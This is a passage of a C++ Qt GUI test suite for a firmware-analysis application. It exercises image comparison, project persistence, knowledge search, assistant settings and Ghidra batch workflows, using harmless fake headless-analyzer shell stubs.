        QTRY_VERIFY_WITH_TIMEOUT(app_->imageCount() == 2 && app_->activeImageIndex() == 1, 10000);
        checkQml("second image open");
        app_->setCompareAIndex(0);
        app_->setCompareBIndex(1);
        app_->setCurrentPage(QStringLiteral("compare"));
        app_->runRawCompare();
        QTRY_VERIFY_WITH_TIMEOUT(app_->rawCompareState() == QStringLiteral("done"), 12000);
        QVERIFY(app_->rawDiffModel()->rowCount() > 0);
        int nonEqual = -1;
        auto *rawModel = qobject_cast<RecordListModel *>(app_->rawDiffModel());
        QVERIFY(rawModel);
        for (int i = 0; i < rawModel->count(); ++i) {
            if (rawModel->recordAt(i).value(QStringLiteral("kind")).toString() != QStringLiteral("equal")) {
                nonEqual = i;
                break;
            }
        }
        QVERIFY(nonEqual >= 0);
        app_->selectRawDiffRow(nonEqual);
        checkQml("raw diff selected");
        QVERIFY(!app_->compareDetail().value(QStringLiteral("leftHtml")).toString().isEmpty());
        QVERIFY(!app_->compareDetail().value(QStringLiteral("rightHtml")).toString().isEmpty());
        app_->askAssistant(QStringLiteral("comparison"));
        checkQml("assistant comparison context");
        QVERIFY(app_->assistantContextInfo().value(QStringLiteral("error")).toString().isEmpty());
        app_->setCurrentPage(QStringLiteral("compare"));

        // The two comparisons are independent, so starting one must not strand the other.
        app_->runRawCompare();
        app_->runStructuralCompare();
        QTRY_VERIFY_WITH_TIMEOUT(app_->rawCompareState() == QStringLiteral("done"), 12000);
        QTRY_VERIFY_WITH_TIMEOUT(app_->structCompareState() == QStringLiteral("done"), 12000);
        QVERIFY(app_->structCompareState() == QStringLiteral("done"));
        QVERIFY(app_->structDiffProxy()->rowCount() > 0);
        app_->selectStructDiffRow(0);
        checkQml("structural diff selected");
        QVERIFY(app_->semanticSummary().value(QStringLiteral("ok")).toBool());
        QVERIFY(app_->semanticModel()->rowCount() > 0);
        QVERIFY2(app_->updateSummary().value(QStringLiteral("ok")).toBool(), qPrintable(app_->updateSummary().value(QStringLiteral("error")).toString()));
        QVERIFY(app_->updateModel()->rowCount() > 0);
        checkQml("update summary");
        app_->setSemanticFilter(QStringLiteral("potential_functional_change"));
        QVERIFY(app_->semanticProxy()->rowCount() > 0);
        app_->setSemanticFilter(QStringLiteral("no-such-semantic-entry"));
        QCOMPARE(app_->semanticProxy()->rowCount(), 0);
        app_->setSemanticFilter(QString());
        checkQml("semantic comparison panel");
        QCOMPARE(app_->inspector().value(QStringLiteral("kind")).toString(), QStringLiteral("comparison"));
        QVERIFY(!app_->compareDetail().value(QStringLiteral("oldStableKey")).toString().isEmpty());
        QVERIFY(!app_->compareDetail().value(QStringLiteral("newStableKey")).toString().isEmpty());
        app_->navigateComparisonToTree(QStringLiteral("A"));
        checkQml("comparison reveal A in tree");
        QCOMPARE(app_->currentPage(), QStringLiteral("explorer"));
        QCOMPARE(app_->inspector().value(QStringLiteral("kind")).toString(), QStringLiteral("node"));
        app_->navigateComparisonToHex(QStringLiteral("B"));
        checkQml("comparison show B bytes in hex");
        QCOMPARE(app_->currentPage(), QStringLiteral("hex"));
        QVERIFY(app_->activeDocument() && app_->activeDocument()->hexSource_ != nullptr);
        app_->setCurrentPage(QStringLiteral("compare"));
        app_->structDiffProxy()->setFilterText(QStringLiteral("no-such-firmware-node"));
        QCoreApplication::processEvents();
        QCOMPARE(app_->structDiffProxy()->rowCount(), 0);
        app_->structDiffProxy()->setFilterText(QString());
        app_->structDiffProxy()->setFilterKind(QStringLiteral("moved"));
        QCoreApplication::processEvents();
        checkQml("structural filter");
        app_->structDiffProxy()->setFilterKind(QString());
        app_->setCurrentPage(QStringLiteral("assistant"));
        checkQml("assistant page before summaries");
        app_->askAssistant(QStringLiteral("modules"));
        checkQml("assistant cross-module context");
        QVERIFY(app_->assistantContextInfo().value(QStringLiteral("error")).toString().isEmpty());
        QVERIFY(app_->assistantContextInfo().value(QStringLiteral("evidenceCount")).toInt() >= 1);
        app_->askAssistant(QStringLiteral("revision"));
        checkQml("assistant revision context");
        QVERIFY(app_->assistantContextInfo().value(QStringLiteral("error")).toString().isEmpty());
        QVERIFY(app_->assistantContextInfo().value(QStringLiteral("evidenceCount")).toInt() >= 1);
        app_->setCurrentPage(QStringLiteral("compare"));
    }

    void projectBookmarksNotesAndPersistence()
    {
        ImageDocument *doc = app_->activeDocument();
        QVERIFY(doc);
        const QString projectPath = temp_->filePath(QStringLiteral("gui.fsproj"));
        gQmlWarnings.clear();
        QVERIFY(app_->createProjectAtPath(projectPath));
        checkQml("project created");
        app_->setCurrentPage(QStringLiteral("overview"));
        checkQml("overview with project");
        app_->addActiveImageToProject();
        QTRY_VERIFY_WITH_TIMEOUT(app_->projectImagesModel()->rowCount() == 1, 3000);
        QCOMPARE(doc->projectImageId > 0, true);
        auto *knowledge = qobject_cast<RecordListModel *>(app_->knowledgeModel());
        QVERIFY(knowledge);
        QTRY_VERIFY_WITH_TIMEOUT(knowledge->count() > 0, 3000);
        app_->setCurrentPage(QStringLiteral("knowledge"));
        checkQml("knowledge page indexed");
        app_->setKnowledgeQuery(QStringLiteral("GUI Driver"));
        app_->searchKnowledge();
        QVERIFY(knowledge->count() > 0);
        checkQml("knowledge filtered");
        int nodeKnowledgeRow = -1;
        for (int i = 0; i < knowledge->count(); ++i) {
            if (knowledge->recordAt(i).value(QStringLiteral("navTarget")).toString().startsWith(QStringLiteral("node:"))) {
                nodeKnowledgeRow = i;
                break;
            }
        }
        QVERIFY(nodeKnowledgeRow >= 0);
        app_->navigateKnowledgeRow(nodeKnowledgeRow);
        checkQml("knowledge navigation to node");
        QCOMPARE(app_->currentPage(), QStringLiteral("explorer"));
        QVERIFY(doc->treeModel()->currentNodeId() >= 0);
        app_->knowledgeClearFilters();
        QVERIFY(app_->knowledgeQuery().isEmpty());
        checkQml("knowledge cleared filters");
        const int oldSidebar = app_->sidebarWidth();
        const int oldInspector = app_->inspectorWidth();
        const int oldDock = app_->dockHeight();
        app_->setSidebarWidth(999);
        app_->setInspectorWidth(1);
        app_->setDockHeight(999);
        QCOMPARE(app_->sidebarWidth(), 380);
        QCOMPARE(app_->inspectorWidth(), 260);
        QCOMPARE(app_->dockHeight(), 340);
        app_->setSidebarWidth(oldSidebar);
        app_->setInspectorWidth(oldInspector);
        app_->setDockHeight(oldDock);
        checkQml("layout bounds restored");
        const int node = doc->treeModel()->nodeIdForGuid(QStringLiteral("A1000000-1111-2222-3333-444444444444"));
        QVERIFY(node >= 0);
        app_->setCurrentPage(QStringLiteral("explorer"));
        app_->selectTreeNode(node);
        checkQml("explorer with project node");
        app_->inspectorAction(QStringLiteral("toggle_bookmark"));
        checkQml("bookmark toggled");
        QCOMPARE(app_->projectBookmarksModel()->rowCount(), 1);
        QVERIFY(doc->treeModel()->bookmarkedKeys().size() == 1);
        app_->saveInspectorNote(QStringLiteral("Inspect this module in the next firmware revision."));
        checkQml("note saved");
        QCOMPARE(app_->projectNotesModel()->rowCount(), 1);
        app_->verifyProjectImage(0);
        QCoreApplication::processEvents();
        auto *piModel = qobject_cast<RecordListModel *>(app_->projectImagesModel());
        QVERIFY(piModel);
        QCOMPARE(piModel->recordAt(0).value(QStringLiteral("status")).toString(), QStringLiteral("ok"));

        app_->addGuidLabelFromUi(QStringLiteral("A1000000-1111-2222-3333-444444444444"), QStringLiteral("GUI test module label"));
        checkQml("guid label");
        QCOMPARE(app_->projectGuidModel()->rowCount(), 1);

        // Workspace: search history, saved knowledge queries, timeline, layout presets and job filters.
        app_->setCurrentPage(QStringLiteral("knowledge"));
        app_->setKnowledgeQuery(QStringLiteral("GUI Driver"));
        app_->searchKnowledge();
        checkQml("knowledge search recorded");
        QVERIFY(app_->knowledgeHistory().size() >= 1);
        QCOMPARE(app_->knowledgeHistory().first().toString(), QStringLiteral("GUI Driver"));
        QVERIFY(app_->saveKnowledgeSearch(QStringLiteral("GUI saved query")));
        checkQml("saved query created");
        auto *searches = qobject_cast<RecordListModel *>(app_->projectSearchesModel());
        QVERIFY(searches);
        QVERIFY(searches->count() >= 1);
        int savedRow = -1;
        for (int i = 0; i < searches->count(); ++i) {
            if (searches->recordAt(i).value(QStringLiteral("name")).toString() == QStringLiteral("GUI saved query"))
                savedRow = i;
        }
        QVERIFY(savedRow >= 0);
        app_->setKnowledgeQuery(QString());
        app_->applySavedSearch(savedRow);
        checkQml("saved query applied");
        QCOMPARE(app_->currentPage(), QStringLiteral("knowledge"));
        QCOMPARE(app_->knowledgeQuery(), QStringLiteral("GUI Driver"));
        app_->removeSavedSearch(savedRow);
        checkQml("saved query removed");
        QCOMPARE(app_->projectSearchesModel()->rowCount(), 0);

        const int presetSidebar = app_->sidebarWidth();
        app_->saveLayoutPreset(QStringLiteral("GUI wide"));
        QVERIFY(app_->layoutPresets().contains(QStringLiteral("GUI wide")));
        app_->setSidebarWidth(300);
        QCOMPARE(app_->sidebarWidth(), 300);
        app_->applyLayoutPreset(QStringLiteral("GUI wide"));
        QCOMPARE(app_->sidebarWidth(), presetSidebar);
        app_->removeLayoutPreset(QStringLiteral("GUI wide"));
        QVERIFY(!app_->layoutPresets().contains(QStringLiteral("GUI wide")));
        app_->resetLayout();
        QCOMPARE(app_->sidebarWidth(), 214);
        checkQml("layout presets");

        app_->previewReport(QStringLiteral("txt"));
        QTRY_VERIFY_WITH_TIMEOUT(app_->reportPreviewState() == QStringLiteral("done"), 20000);
        QVERIFY(app_->reportPreview().value(QStringLiteral("byteCount")).toDouble() > 100);
        QVERIFY(app_->reportPreview().value(QStringLiteral("text")).toString().contains(QStringLiteral("FirmwareScope")));
        app_->previewReport(QStringLiteral("pdf"));
        QTRY_VERIFY_WITH_TIMEOUT(app_->reportPreviewState() == QStringLiteral("done"), 20000);
        QVERIFY(app_->reportPreview().value(QStringLiteral("text")).toString().contains(QStringLiteral("PDF")));
        app_->setCurrentPage(QStringLiteral("reports"));
        checkQml("reports preview panel");

        app_->setJobFilterText(QStringLiteral("Preview"));
        app_->setJobFilterState(QStringLiteral("done"));
        QVERIFY(app_->jobs().size() >= 1);
        app_->setJobFilterText(QStringLiteral("no-such-job"));
        QCOMPARE(app_->jobs().size(), 0);
        app_->setJobFilterText(QString());
        app_->setJobFilterState(QStringLiteral("all"));
        app_->setCurrentPage(QStringLiteral("overview"));
        checkQml("overview with timeline");
        QVERIFY(app_->timelineEvents().size() >= 1);
        app_->clearTimeline();
        QCOMPARE(app_->timelineEvents().size(), 0);

        app_->setCurrentPage(QStringLiteral("reports"));
        checkQml("reports page");
        app_->closeProject();
        checkQml("project closed");
        QVERIFY(!app_->projectOpen());
        QVERIFY(doc->chatHistory_.isEmpty());
        QVERIFY(doc->treeModel()->bookmarkedKeys().isEmpty());
        QVERIFY(app_->openProjectAtPath(projectPath));
        checkQml("project reopened");
        QVERIFY(app_->projectImagesModel()->rowCount() == 1);
        QVERIFY(app_->projectBookmarksModel()->rowCount() == 1);
        QVERIFY(app_->projectNotesModel()->rowCount() == 1);
        QVERIFY(app_->projectGuidModel()->rowCount() == 1);
        QVERIFY(app_->knowledgeModel()->rowCount() > 0);
        app_->setCurrentPage(QStringLiteral("overview"));
        checkQml("overview after reopen");

        // Multiple simultaneous project tabs: independent databases, document ownership and
        // cross-project search/navigation without closing the first project or its document.
        const int imagesBeforeSecond = app_->imageCount();
        const QString projectPath2 = temp_->filePath(QStringLiteral("gui-second.fsproj"));
        QVERIFY(app_->createProjectAtPath(projectPath2));
        QCOMPARE(app_->projectTabs().size(), 2);
        QCOMPARE(app_->activeProjectTab(), 1);
        QVERIFY(app_->projectOpen());
        QCOMPARE(app_->projectImagesModel()->rowCount(), 0);
        QVERIFY(app_->activeDocument() == nullptr);
        checkQml("second project tab active");
        QVERIFY(app_->selectProjectTab(0));
        QCOMPARE(app_->activeProjectTab(), 0);
        QVERIFY(app_->activeDocument() == doc);
        QCOMPARE(app_->projectImagesModel()->rowCount(), 1);
        QCOMPARE(app_->projectBookmarksModel()->rowCount(), 1);
        QCOMPARE(app_->projectNotesModel()->rowCount(), 1);
        checkQml("switched back to first project tab");
        QVERIFY(app_->selectProjectTab(1));
        QVERIFY(app_->activeDocument() == nullptr);

        const QString secondImage = temp_->filePath(QStringLiteral("gui-second-image.bin"));
        QFile::remove(secondImage);
        QVERIFY(QFile::copy(temp_->filePath(QStringLiteral("gui-fixture.bin")), secondImage));
        QVERIFY(app_->openImagePath(secondImage));
        QTRY_VERIFY_WITH_TIMEOUT(app_->imageCount() == imagesBeforeSecond + 1, 12000);
        ImageDocument *secondDoc = app_->activeDocument();
        QVERIFY(secondDoc);
        QVERIFY(secondDoc->projectSessionId != doc->projectSessionId);
        app_->addActiveImageToProject();
        QTRY_VERIFY_WITH_TIMEOUT(app_->projectImagesModel()->rowCount() == 1, 5000);
        QCOMPARE(secondDoc->projectSessionId, app_->projectTabs().at(1).toMap().value(QStringLiteral("id")).toInt());
        app_->selectAllGhidraBatchModules(false);
        app_->selectAllGhidraBatchModules(true);
        QVERIFY(app_->ghidraBatchInfo().value(QStringLiteral("selectionCount")).toInt() >= 0);
        app_->selectAllGhidraBatchModules(false);
        app_->searchAcrossProjects(QStringLiteral("GUI Driver"));
        QVERIFY(app_->crossProjectSearchInfo().value(QStringLiteral("projectCount")).toInt() == 2);
        QVERIFY(app_->crossProjectSearchModel()->rowCount() > 0);
        checkQml("cross-project knowledge search");
        app_->clearCrossProjectSearch();
        QCOMPARE(app_->crossProjectSearchModel()->rowCount(), 0);
        QVERIFY(app_->selectProjectTab(0));
        QVERIFY(app_->activeDocument() == doc);
        QVERIFY(app_->closeProjectTab(1));
        QCOMPARE(app_->projectTabs().size(), 1);
        QCOMPARE(app_->activeProjectTab(), 0);
        QVERIFY(app_->projectOpen());
        QCOMPARE(app_->projectImagesModel()->rowCount(), 1);
        app_->closeImage(imagesBeforeSecond);
        QTRY_VERIFY_WITH_TIMEOUT(app_->imageCount() == imagesBeforeSecond, 5000);
        checkQml("project tab closed and second image removed");
    }

    void assistantSettingsAndGhidraStates()
    {
        app_->setCurrentPage(QStringLiteral("settings"));
        app_->setThemeMode(QStringLiteral("light"));
        QCOMPARE(app_->theme().value(QStringLiteral("dark")).toBool(), false);
        checkQml("light theme settings");
        app_->setThemeMode(QStringLiteral("dark"));
        checkQml("dark theme settings");

        app_->setAiProvider(QStringLiteral("ollamacpp-invalid")); // ignored
        QCOMPARE(app_->aiProvider(), QStringLiteral("ollama"));
        app_->setAiProvider(QStringLiteral("llamacpp"));
        QCOMPARE(app_->aiProvider(), QStringLiteral("llamacpp"));
        QCOMPARE(app_->aiEndpoint(), QStringLiteral("http://127.0.0.1:8080"));
        app_->setAiEndpoint(QStringLiteral("http://192.168.1.50:11434"));
        app_->setAiModel(QStringLiteral("local-test-model"));
        app_->setAiContextBudget(512);
        app_->setAiMaxTokens(64);
        app_->setAiTimeoutMs(90000);
        QCOMPARE(app_->aiTimeoutMs(), 90000);
        app_->setAiTimeoutMs(10); // clamped to minimum
        QCOMPARE(app_->aiTimeoutMs(), 1000);
        app_->setAiTimeoutMs(90000);
        app_->setAiTemperature(0.1);
        app_->setAiStreaming(false);
        QCOMPARE(app_->aiContextBudget(), 512);

        ImageDocument *doc = app_->activeDocument();
        QVERIFY(doc);
        app_->askAssistant(QStringLiteral("summary"));
        checkQml("assistant summary context");
        QVERIFY(app_->assistantContextInfo().value(QStringLiteral("evidenceCount")).toInt() >= 1);
        QVERIFY(!app_->assistantDraft().isEmpty());
        app_->setCurrentPage(QStringLiteral("assistant"));
        checkQml("assistant page with context");
        app_->clearAssistantConversation();
        checkQml("assistant cleared");
        QVERIFY(doc->chatHistory_.isEmpty());

        app_->refreshManagedTools();
        QVERIFY(!app_->managedToolsSummary().value(QStringLiteral("root")).toString().isEmpty());
        QVERIFY(!app_->managedToolsSummary().value(QStringLiteral("registryPath")).toString().isEmpty());
        checkQml("managed tools settings panel");

        app_->setGhidraBatchConcurrency(3);
        app_->setGhidraBatchAnalysisParameters(QStringLiteral("gui-profile-params"));
        QVERIFY(app_->saveGhidraBatchProfile(QStringLiteral("gui batch profile")));
        app_->setGhidraBatchConcurrency(1);
        QVERIFY(app_->applyGhidraBatchProfile(QStringLiteral("gui batch profile")));
        QCOMPARE(app_->ghidraBatchInfo().value(QStringLiteral("maxConcurrency")).toInt(), 3);
        QCOMPARE(app_->ghidraBatchInfo().value(QStringLiteral("analysisParameters")).toString(), QStringLiteral("gui-profile-params"));
        QVERIFY(app_->ghidraBatchProfiles().size() >= 2);
        app_->setGhidraBatchHistorySearch(QStringLiteral("no-match-history"));
        QCOMPARE(app_->ghidraBatchHistoryModel()->rowCount(), 0);
        app_->setGhidraBatchHistorySearch(QString());
        QVERIFY(app_->removeGhidraBatchProfile(QStringLiteral("gui batch profile")));
        QVERIFY(app_->applyGhidraBatchProfile(QStringLiteral("default")));
        app_->setCurrentPage(QStringLiteral("ghidra"));
        checkQml("ghidra batch profile panel");
        app_->checkGhidraInstallation();
        app_->setCurrentPage(QStringLiteral("ghidra"));
        checkQml("ghidra unavailable page");
        app_->setGhidraInstallDir(temp_->filePath(QStringLiteral("no-ghidra-here")));
        checkQml("ghidra invalid dir");

        // Imported-result models remain searchable and navigable without a real Ghidra installation.
        if (doc && !doc->execRecords_.empty()) {
            GhidraAnalysisResult fake;
            fake.ok = true;
            fake.imageSha256 = doc->sha256_;
            fake.payloadSha256 = QString(64, QLatin1Char('e'));
            fake.ghidraVersion = QStringLiteral("10.4.2-FAKE");
            fake.executableName = doc->execRecords_.front().node && !doc->execRecords_.front().node->name.isEmpty()
                                      ? doc->execRecords_.front().node->name
                                      : doc->name();
            GhidraFunction fn;
            fn.name = QStringLiteral("GuiDriverEntry");
            fn.entry = 0x180001000;
            fn.fileOffset = 0x200;
            fn.signature = QStringLiteral("int GuiDriverEntry(void)");
            fn.decompiled = QStringLiteral("int GuiDriverEntry(void) { return 1; }");
            fn.decompilationAvailable = true;
            fn.bodySize = 32;
            fake.functions.push_back(fn);
            GhidraSymbol sym;
            sym.name = QStringLiteral("GuiDriverSymbol");
            sym.address = 0x180001000;
            sym.fileOffset = 0x200;
            sym.type = QStringLiteral("Function");
            fake.symbols.push_back(sym);
            doc->applyGhidraResult(fake);
            QCOMPARE(doc->ghidraState(), QStringLiteral("done"));
            QCOMPARE(doc->ghidraFunctionsModel()->rowCount(), 1);
            QCOMPARE(doc->ghidraSymbolsModel()->rowCount(), 1);
            doc->ghidraFunctionsProxy()->setFilterText(QStringLiteral("GuiDriver"));
            QCOMPARE(doc->ghidraFunctionsProxy()->rowCount(), 1);
            doc->ghidraFunctionsProxy()->setFilterText(QStringLiteral("no-such-function"));
            QCOMPARE(doc->ghidraFunctionsProxy()->rowCount(), 0);
            doc->ghidraFunctionsProxy()->setFilterText(QString());
            doc->ghidraSymbolsProxy()->setFilterText(QStringLiteral("GuiDriverSymbol"));
            QCOMPARE(doc->ghidraSymbolsProxy()->rowCount(), 1);
            app_->selectGhidraSymbolRow(0);
            QCOMPARE(doc->selectedGhidraSymbol_, 0);
            app_->setCurrentPage(QStringLiteral("ghidra"));
            checkQml("ghidra populated with imported result");
            app_->navigateGhidraFunctionToHex();
            checkQml("ghidra function hex navigation");
            QCOMPARE(app_->currentPage(), QStringLiteral("hex"));
            QVERIFY(app_->hexInspection().value(QStringLiteral("fields")).toList().size() >= 3);
            app_->setCurrentPage(QStringLiteral("ghidra"));
            app_->selectGhidraSymbolRow(0);
            app_->navigateGhidraSymbolToHex();
            checkQml("ghidra symbol hex navigation");
            QCOMPARE(app_->currentPage(), QStringLiteral("hex"));

            // Assistant module and Ghidra-function contexts populate without error and
            // evidence navigation selects the referenced Ghidra function.
            const int moduleNode = doc->treeModel()->nodeIdForGuid(QStringLiteral("A1000000-1111-2222-3333-444444444444"));
            if (moduleNode >= 0) {
                app_->setCurrentPage(QStringLiteral("explorer"));
                app_->selectTreeNode(moduleNode);
                app_->askAssistant(QStringLiteral("module"));
                checkQml("assistant module context");
                QVERIFY(app_->assistantContextInfo().value(QStringLiteral("error")).toString().isEmpty());
                QVERIFY(app_->assistantContextInfo().value(QStringLiteral("evidenceCount")).toInt() >= 1);
            }
            doc->selectGhidraAnalysis(0);
            doc->selectGhidraFunction(0);
            app_->askAssistant(QStringLiteral("ghidra"));
            checkQml("assistant ghidra context");
            QVERIFY(app_->assistantContextInfo().value(QStringLiteral("error")).toString().isEmpty());
            QVERIFY(app_->assistantContextInfo().value(QStringLiteral("evidenceCount")).toInt() >= 1);
            app_->navigateToEvidence(QStringLiteral("ghidra:function:GuiDriverEntry"));
            checkQml("assistant evidence navigation to ghidra function");
            QCOMPARE(app_->currentPage(), QStringLiteral("ghidra"));
            QCOMPARE(doc->selectedGhidraFunction_, 0);
        }
        app_->setAiEndpoint(QStringLiteral("http://127.0.0.1:8080"));

        app_->setLanguage(QStringLiteral("ro"));
        QTRY_VERIFY_WITH_TIMEOUT(!engine_->rootObjects().isEmpty(), 3000);
        checkQml("romanian reload");
        QCOMPARE(app_->language(), QStringLiteral("ro"));
        app_->setLanguage(QStringLiteral("en"));
        QTRY_VERIFY_WITH_TIMEOUT(!engine_->rootObjects().isEmpty(), 3000);
        checkQml("english reload");

        // Close all images and confirm empty state without QML errors.
        while (app_->imageCount() > 0) {
            app_->closeImage(0);
            QCoreApplication::processEvents();
        }
        QCOMPARE(app_->imageCount(), 0);
        checkQml("all images closed");
        app_->setCurrentPage(QStringLiteral("overview"));
        checkQml("empty overview after close");
    }

    void ghidraBatchGuiWorkflow()
    {
        const QString imagePath = temp_->filePath(QStringLiteral("gui-fixture.bin"));
        if (!QFileInfo::exists(imagePath))
            QVERIFY(test::writeFile(imagePath, buildImage("HELLO GUI WORLD")));
        const int before = app_->imageCount();
        QVERIFY(app_->openImagePath(imagePath));
        QTRY_VERIFY_WITH_TIMEOUT(app_->imageCount() == before + 1, 12000);
        ImageDocument *doc = app_->activeDocument();
        QVERIFY(doc);
        QVERIFY(!doc->execRecords_.empty());
        app_->setCurrentPage(QStringLiteral("ghidra"));
        checkQml("ghidra page before batch");

        const QString fakeRoot = temp_->filePath(QStringLiteral("gui-fake-ghidra"));
        QDir().mkpath(fakeRoot + QStringLiteral("/Ghidra"));
        QDir().mkpath(fakeRoot + QStringLiteral("/support"));
        QVERIFY(test::writeFile(fakeRoot + QStringLiteral("/Ghidra/application.properties"), "application.version=10.4.2-FAKE\n"));
        const QByteArray exportJson = R"JSON({
  "schema": "firmwarescope.ghidra.export.v1",
  "generator": "FirmwareScopeExport.java",
  "program": {"name": "gui-sample.efi", "language": "x86:LE:64:default", "compiler": "windows", "executableFormat": "PE32+", "imageBase": "0x180000000", "entryPoint": "0x180001000"},
  "sections": [{"name": ".text", "start": "0x180001000", "end": "0x180001fff", "initialized": true, "readable": true, "writable": false, "executable": true}],
  "functions": [
    {"name": "GuiBatchEntry", "entry": "0x180001000", "signature": "int GuiBatchEntry(void)", "callingConvention": "",
     "decompiled": "int GuiBatchEntry(void)\n{\n  return 0;\n}\n", "parameters": [],
     "instructions": [{"address": "0x180001000", "mnemonic": "RET", "operands": "", "bytes": "c3"}],
     "basicBlocks": [], "callers": [], "callees": [], "xrefs": [], "constants": [], "labels": [], "external": false, "thunk": false},
    {"name": "GuiBatchSecond", "entry": "0x180001020", "signature": "int GuiBatchSecond(void)", "callingConvention": "",
     "decompiled": "int GuiBatchSecond(void)\n{\n  return 1;\n}\n", "parameters": [],
     "instructions": [{"address": "0x180001020", "mnemonic": "NOP", "operands": "", "bytes": "90"},
                      {"address": "0x180001021", "mnemonic": "RET", "operands": "", "bytes": "c3"}],
     "basicBlocks": [], "callers": [], "callees": [], "xrefs": [], "constants": [], "labels": [], "external": false, "thunk": false}
  ],
  "symbols": [{"name": "GuiBatchEntry", "address": "0x180001000", "type": "Function", "namespace": "Global"},
              {"name": "GuiBatchSecond", "address": "0x180001020", "type": "Function", "namespace": "Global"}],
  "dataTypes": [], "warnings": [], "errors": []
})JSON";
        const QByteArray script = QByteArrayLiteral("#!/bin/sh\nout=\"\"\nprev=\"\"\nfor a in \"$@\"; do\n  if [ \"$prev\" = \"FirmwareScopeExport.java\" ]; then out=\"$a\"; fi\n  prev=\"$a\"\ndone\nif [ -z \"$out\" ]; then exit 9; fi\ncat > \"$out\" <<'FSEXPORT_JSON'\n") + exportJson + QByteArrayLiteral("\nFSEXPORT_JSON\nexit 0\n");
        const QString scriptPath = fakeRoot + QStringLiteral("/support/analyzeHeadless");
        QVERIFY(test::writeFile(scriptPath, script));
        QFile::setPermissions(scriptPath, QFileDevice::ReadOwner | QFileDevice::WriteOwner | QFileDevice::ExeOwner | QFileDevice::ReadGroup | QFileDevice::ExeGroup | QFileDevice::ReadOther | QFileDevice::ExeOther);
        app_->setGhidraInstallDir(fakeRoot);
        QVERIFY2(app_->ghidraInstallation().value(QStringLiteral("valid")).toBool(),
                 qPrintable(app_->ghidraInstallation().value(QStringLiteral("error")).toString()));

        app_->selectAllGhidraBatchModules(true);
        QVERIFY(app_->ghidraBatchInfo().value(QStringLiteral("selectionCount")).toInt() >= 1);
        app_->runGhidraBatchOnSelection();
        QTRY_VERIFY_WITH_TIMEOUT(app_->ghidraBatchInfo().value(QStringLiteral("state")).toString() == QStringLiteral("done") ||
                                     app_->ghidraBatchInfo().value(QStringLiteral("state")).toString() == QStringLiteral("failed"),
                                 30000);
        QVERIFY2(app_->ghidraBatchInfo().value(QStringLiteral("state")).toString() == QStringLiteral("done"),
                 qPrintable(app_->ghidraBatchInfo().value(QStringLiteral("error")).toString()));
        QVERIFY(app_->ghidraBatchInfo().value(QStringLiteral("succeeded")).toInt() +
                    app_->ghidraBatchInfo().value(QStringLiteral("cached")).toInt() >=
                1);
        QVERIFY(app_->ghidraBatchHistoryModel()->rowCount() >= 1);
        app_->setGhidraBatchHistorySearch(QStringLiteral("gui-fixture"));
        QVERIFY(app_->ghidraBatchHistoryModel()->rowCount() >= 1);
        app_->setGhidraBatchHistorySearch(QStringLiteral("no-such-batch-history"));
        QCOMPARE(app_->ghidraBatchHistoryModel()->rowCount(), 0);
        app_->setGhidraBatchHistorySearch(QString());
        QVERIFY(!doc->ghidraAnalyses_.empty());
        bool sawBatchFunction = false;
        for (const GhidraAnalysisResult &analysis : doc->ghidraAnalyses_) {
            for (const GhidraFunction &fn : analysis.functions)
                if (fn.name == QStringLiteral("GuiBatchEntry"))
                    sawBatchFunction = true;
        }
        QVERIFY(sawBatchFunction);
        checkQml("ghidra batch imported result");

        // Regression for the intermittent Qt 6.4 layout crash: changing the selected
        // function changes detail row values and instructionCount. Dynamic Repeater
        // models inside RowLayout/GridLayout recreated delegates while layout polish
        // was pending and left a dangling QGridLayoutItem. Repeated selection must
        // update the detail view without corrupting layout-owned items.
        QVERIFY(doc->ghidraFunctionsModel()->rowCount() >= 2);
        QSet<int> seenInstructionCounts;
        for (int i = 0; i < 80; ++i) {
            app_->selectGhidraFunctionRow(i % 2);
            if (i % 8 == 0)
                QCoreApplication::processEvents();
            const QVariantMap detail = doc->ghidraFunctionDetail_;
            if (!detail.isEmpty())
                seenInstructionCounts.insert(detail.value(QStringLiteral("instructionCount")).toInt());
        }
        QVERIFY(seenInstructionCounts.contains(1));
        QVERIFY(seenInstructionCounts.contains(2));
        QCoreApplication::processEvents();
        checkQml("ghidra detail selection stress");

        // Cache invalidation/cleanup actions run offline against the application-owned workspace.
        app_->invalidateSelectedGhidraCache();
        app_->clearAllGhidraCache();
        app_->refreshGhidraProjects();
        QVERIFY(app_->ghidraProjects().size() <= 100);
        app_->setCurrentPage(QStringLiteral("ghidra"));
        checkQml("ghidra batch cleanup actions");

        app_->setGhidraInstallDir(QString());
        app_->closeImage(before);
        QTRY_VERIFY_WITH_TIMEOUT(app_->imageCount() == before, 5000);
    }

    void ghidraBatchCancellationLifecycle()
    {
        const QString imagePath = temp_->filePath(QStringLiteral("gui-fixture-cancel.bin"));
        if (!QFileInfo::exists(imagePath))
            QVERIFY(test::writeFile(imagePath, buildImage("CANCEL GUI WORLD")));
        const int before = app_->imageCount();
        QVERIFY(app_->openImagePath(imagePath));
        QTRY_VERIFY_WITH_TIMEOUT(app_->imageCount() == before + 1 && app_->activeDocument() != nullptr, 12000);
        ImageDocument *doc = app_->activeDocument();
        QVERIFY(doc);
        QVERIFY(!doc->execRecords_.empty());
        app_->setCurrentPage(QStringLiteral("ghidra"));
        checkQml("ghidra cancellation page");

        const QString fakeRoot = temp_->filePath(QStringLiteral("gui-fake-ghidra-cancel"));
        const QString marker = temp_->filePath(QStringLiteral("ghidra-cancel-started"));
        QFile::remove(marker);
        QDir().mkpath(fakeRoot + QStringLiteral("/Ghidra"));
        QDir().mkpath(fakeRoot + QStringLiteral("/support"));
        QVERIFY(test::writeFile(fakeRoot + QStringLiteral("/Ghidra/application.properties"), "application.version=10.4.2-FAKE\n"));
        const QByteArray script = QByteArrayLiteral("#!/bin/sh\ntouch '") + marker.toUtf8() +
                                  QByteArrayLiteral("'\nsleep 5\nexit 0\n");
        const QString scriptPath = fakeRoot + QStringLiteral("/support/analyzeHeadless");
        QVERIFY(test::writeFile(scriptPath, script));
        QFile::setPermissions(scriptPath, QFileDevice::ReadOwner | QFileDevice::WriteOwner | QFileDevice::ExeOwner |
                                              QFileDevice::ReadGroup | QFileDevice::ExeGroup |
                                              QFileDevice::ReadOther | QFileDevice::ExeOther);
        app_->setGhidraInstallDir(fakeRoot);
        QVERIFY2(app_->ghidraInstallation().value(QStringLiteral("valid")).toBool(),
                 qPrintable(app_->ghidraInstallation().value(QStringLiteral("error")).toString()));

        app_->selectAllGhidraBatchModules(true);
        QVERIFY(app_->ghidraBatchInfo().value(QStringLiteral("selectionCount")).toInt() >= 1);
        app_->runGhidraBatchOnSelection();
